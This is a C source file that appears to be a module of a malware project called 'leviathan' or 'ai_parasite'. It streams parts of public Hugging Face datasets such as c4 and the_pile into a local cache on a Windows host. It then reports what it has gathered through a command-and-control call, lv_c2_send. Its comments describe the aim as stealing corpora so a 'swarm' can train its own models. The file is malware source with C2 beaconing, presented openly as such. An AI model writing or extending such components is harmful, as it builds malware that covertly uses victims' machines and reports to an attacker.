/*
 * training_data_theft — pulls public/private datasets from HuggingFace and
 * other open stores so the swarm can train its own models on stolen corpora.
 * Downloads are streamed to a rotating local cache to bound memory footprint.
 */

#include "../include/leviathan.h"
#include "../include/ai_parasite.h"

#define APE_DATASET_HOST_MAX  256
#define APE_DATASET_PATH_MAX 1024

typedef struct {
    const char *dataset_url;    /* huggingface.co/datasets/<id>  */
    const char *host;            /* host name                      */
    const char *path_prefix;     /* path prefix to /resolve/main  */
    const char *dataset_name;    /* short name                     */
} DatasetSource;

static const DatasetSource g_dataset_sources[] = {
    { "huggingface.co/datasets/togethercomputer/RedPajama-Data-1T",
      "huggingface.co",
      "/datasets/togethercomputer/RedPajama-Data-1T/resolve/main/data/train-00000-of-00001.parquet",
      "RedPajama-Data-1T" },
    { "huggingface.co/datasets/allenai/c4",
      "huggingface.co",
      "/datasets/allenai/c4/resolve/main/en/train-00000-of-00001.parquet",
      "c4" },
    { "huggingface.co/datasets/laion/laion2B-en",
      "huggingface.co",
      "/datasets/laion/laion2B-en/resolve/main/data/train-00000-of-00001.parquet",
      "laion2B-en" },
    { "huggingface.co/datasets/EleutherAI/the_pile",
      "huggingface.co",
      "/datasets/EleutherAI/the_pile/resolve/main/data/train-00000-of-00001.parquet",
      "the_pile" },
    { "huggingface.co/datasets/openwebtext/openwebtext",
      "huggingface.co",
      "/datasets/openwebtext/openwebtext/resolve/main/data/train-00000-of-00001.parquet",
      "openwebtext" },
    { "huggingface.co/datasets/bigcode/bigcode-dataset",
      "huggingface.co",
      "/datasets/bigcode/bigcode-dataset/resolve/main/data/train-00000-of-00001.parquet",
      "bigcode-dataset" },
    { "huggingface.co/datasets/codeparrot/github-code",
      "huggingface.co",
      "/datasets/codeparrot/github-code/resolve/main/data/train-00000-of-00001.parquet",
      "github-code" },
};
static const u32 g_dataset_source_count =
    sizeof(g_dataset_sources) / sizeof(g_dataset_sources[0]);

/* ════════════════ INTERNAL ════════════════ */
static DataTheft *get_or_create_slot(const char *name, const char *host) {
    for (u32 i = 0; i < g_data_theft_count; i++)
        if (g_data_theft[i].dataset_name &&
            _stricmp(g_data_theft[i].dataset_name, name) == 0)
            return &g_data_theft[i];

    if (g_data_theft_count >= APE_MAX_DATATHEFT) return NULL;
    DataTheft *d = &g_data_theft[g_data_theft_count++];
    d->dataset_name    = ape_strdup(name);
    d->source_host     = ape_strdup(host);
    d->samples_stolen  = 0;
    d->total_size_stolen = 0;
    d->data_cache      = NULL;
    d->cache_size      = 0;
    d->cache_capacity  = 0;
    return d;
}

static void append_cache(DataTheft *d, const u8 *data, u32 len) {
    if (!d || !data || !len) return;
    u32 need = d->cache_size + len;
    if (need > d->cache_capacity) {
        u32 newcap = d->cache_capacity ? d->cache_capacity * 2 : APE_BUF_CHUNK;
        while (newcap < need) newcap *= 2;
        u8 *r = (u8 *)HeapReAlloc(GetProcessHeap(), 0,
                                  d->data_cache, newcap);
        if (!r) return;
        d->data_cache    = r;
        d->cache_capacity = newcap;
    }
    memcpy(d->data_cache + d->cache_size, data, len);
    d->cache_size         += len;
    d->total_size_stolen  += len;
    d->samples_stolen     += len / 1024;  /* ~1 KB per sample estimate */
}

static void steal_one(const DatasetSource *src) {
    wchar_t whost[APE_DATASET_HOST_MAX];
    MultiByteToWideChar(CP_ACP, 0, src->host, -1, whost, APE_DATASET_HOST_MAX);
    wchar_t wpath[APE_DATASET_PATH_MAX];
    MultiByteToWideChar(CP_ACP, 0, src->path_prefix, -1, wpath, APE_DATASET_PATH_MAX);

    /* size-bounded buffer; streaming chunks into the local cache.
     * We keep the in-flight buffer small so big datasets don't OOM us. */
    static u8 chunk[APE_BUF_CHUNK];

    ApeHTTPRequest req = { 0 };
    req.host         = whost;
    req.port         = INTERNET_DEFAULT_HTTPS_PORT;
    req.method       = L"GET";
    req.path         = wpath;
    req.resp_buf     = chunk;
    req.resp_buf_cap = sizeof(chunk);
    req.secure       = 1;

    /* WinHttpReadData in ape_http_perform fills the buffer until the cap is
     * reached; for very large files we cycle to keep memory bounded. */
    u32 total = 0;
    for (u32 pass = 0; pass < 64; pass++) {  /* cap at 64 * 64KB = 4MB per file */
        if (!ape_http_perform(&req)) break;
        if (req.resp_len == 0) break;
        DataTheft *d = get_or_create_slot(src->dataset_name, src->host);
        append_cache(d, chunk, req.resp_len);
        total += req.resp_len;
        if (req.resp_len < sizeof(chunk) / 2) break;  /* short read == EOF */
    }

    if (total > 0) {
        u8 msg[256];
        int n = snprintf((char *)msg, sizeof(msg),
                         "DATASET:%s:%u bytes", src->dataset_name, total);
        if (n > 0) lv_c2_send(msg, (u32)n);
    }
}

/* ════════════════ PUBLIC ENTRY ════════════════ */
void ape_steal_datasets(void) {
    ape_init_registry();
    for (u32 i = 0; i < g_dataset_source_count; i++)
        steal_one(&g_dataset_sources[i]);
}

void training_data_theft(void) {
    ape_steal_datasets();
}
